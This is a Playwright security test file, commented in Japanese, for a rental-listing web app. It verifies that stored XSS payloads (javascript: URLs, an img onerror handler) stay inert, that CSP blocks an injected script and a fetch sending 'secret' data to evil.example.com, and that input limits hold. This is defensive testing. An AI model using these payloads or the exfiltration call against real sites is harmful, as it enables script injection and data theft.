// 差し込みや持ち出しを止められるか、断るときに理由が伝わるか。
const { run, seed, stored, ready, cards, sleep, PIXEL } = require('./helpers.cjs');

// ルールを通さずに直接書く。上限を決める前に保存されたデータを用意するため。
async function force(room, id, fields) {
  const url = `http://127.0.0.1:8080/v1/projects/chintai-fecf9/databases/(default)/documents/lists/${room}/properties/${id}`;
  const res = await fetch(url, {
    method: 'PATCH', headers: { Authorization: 'Bearer owner', 'Content-Type': 'application/json' },
    body: JSON.stringify({ fields })
  });
  if (!res.ok) throw new Error(await res.text());
}
const text = s => ({ stringValue: s });
const toast = (page, word) => page.waitForFunction(w => document.getElementById('status-toast').textContent.includes(w), word);

run('security', async t => {
  const u = await t.user('たろう');
  const page = await u.open();
  await ready(page);
  await u.ctx.route('https://img.example.com/**', r => r.request().url().endsWith('/good.png')
    ? r.fulfill({ body: PIXEL, contentType: 'image/png' }) : r.abort());

  await t.step('危ないURL', async () => {
    await force(t.room, 'evil', {
      name: text('危ない物件'), lat: { doubleValue: 35.46 }, lng: { doubleValue: 139.62 },
      url: text('javascript:window.hacked=1'), memo: text('<img src=x onerror="window.hacked=1">'),
      imageUrls: { arrayValue: { values: [text('javascript:window.hacked=1'), text('https://img.example.com/broken.jpg'), text('https://img.example.com/good.png')] } }
    });
    await cards(page, 1);
    await page.click('.card');
    const links = await page.$$eval('#detail-view a', a => a.map(x => x.getAttribute('href')).join(' '));
    t.check('javascript: のURLはリンクにしない', !/javascript/i.test(links), links);
    t.check('URLの文字は消さずに見せる', (await page.textContent('#detail-view')).includes('javascript:window.hacked=1'));
    await page.waitForSelector('.img-fallback');
    t.check('開けない画像は文言に差し替わり、http 以外の画像は読みに行かない',
      await page.locator('.img-fallback').count() === 1 && await page.locator('.detail__images img').count() === 1);
    t.check('仕込まれた処理は動いていない', await page.evaluate(() => window.hacked === undefined));
    await page.click('#detail-view .btn:has-text("一覧へ")');
  });

  await t.step('CSP', async () => {
    const r = await page.evaluate(async () => {
      const s = document.createElement('script');
      s.textContent = 'window.inlineRan = 1';
      document.body.appendChild(s);
      const sent = await fetch('https://evil.example.com/?data=secret', { mode: 'no-cors' }).then(() => true, () => false);
      return { inline: window.inlineRan === 1, sent };
    });
    t.check('差し込まれたスクリプトは動かない', !r.inline);
    t.check('知らない宛先へは送れない', !r.sent);
    await sleep(100);
    t.check('どちらも CSP が止めている', t.blocked.length >= 2, t.blocked.length);
    t.blocked.length = 0;   // ここで止めたのは狙いどおりなので、最後の確認からは除く
  });

  await t.step('長すぎる入力', async () => {
    const [id] = await seed(page, [{ name: 'ふつうの物件' }]);
    await cards(page, 2);
    await page.locator('.card', { hasText: 'ふつうの物件' }).click();
    await page.click('#detail-view .btn:has-text("編集")');
    await page.fill('[name=memo]', 'あ'.repeat(2001));
    await page.click('#form-save');
    await toast(page, 'メモが長すぎます（2001文字）');
    t.check('長すぎるメモは、送る前に理由を出して止める', await page.locator('#form').isVisible());
    await page.fill('[name=memo]', 'あ'.repeat(2000));
    await page.fill('[name=url]', 'javascript:alert(1)');
    await page.click('#form-save');
    await toast(page, 'http:// か https://');
    t.check('http 以外のURLは保存させない', await page.locator('#form').isVisible());
    await page.fill('[name=url]', 'https://suumo.jp/x');
    await page.click('#form-save');
    await sleep(600);
    const d = await stored(page, t.room, id);
    t.check('上限ちょうどのメモは保存できる', d.memo.length === 2000 && d.url === 'https://suumo.jp/x');
  });

  await t.step('上限を超えた古い物件', async () => {
    await force(t.room, 'legacy', {
      name: text('古い物件'), lat: { doubleValue: 35.46 }, lng: { doubleValue: 139.62 },
      memo: text('長'.repeat(5000)), oldField: text('x')
    });
    await cards(page, 3);
    await page.click('#detail-view .btn:has-text("一覧へ")');
    await page.locator('.card', { hasText: '古い物件' }).click();
    await page.click('#detail-view .btn:has-text("編集")');
    await page.fill('[name=rent]', '70000');
    await page.click('#form-save');
    await sleep(600);
    const d = await stored(page, t.room, 'legacy');
    t.check('長いメモが残っていても家賃を直せて、メモも減らない', d.rent === 70000 && d.memo.length === 5000, d.rent);
  });

  await t.step('中継サーバーの案内', async () => {
    await page.click('#btn-menu');
    t.check('短い合言葉は当てられやすいと知らせる', (await page.textContent('#extract-state')).includes('12文字以上'));
    await page.click('#menu-close');
    await u.ctx.unroute(t.WORKER);
    await u.ctx.route(t.WORKER, r => r.fulfill({ status: 429, json: { error: 'rate_limited' } }));
    await page.click('#btn-add');
    await page.fill('#autofill-input', 'https://suumo.jp/y');
    await page.click('#autofill-run');
    await page.waitForFunction(() => document.getElementById('form').textContent.includes('1分ほど置いて'));
    t.check('回数制限に当たったら、待てばよいと分かる', true);
  });
});
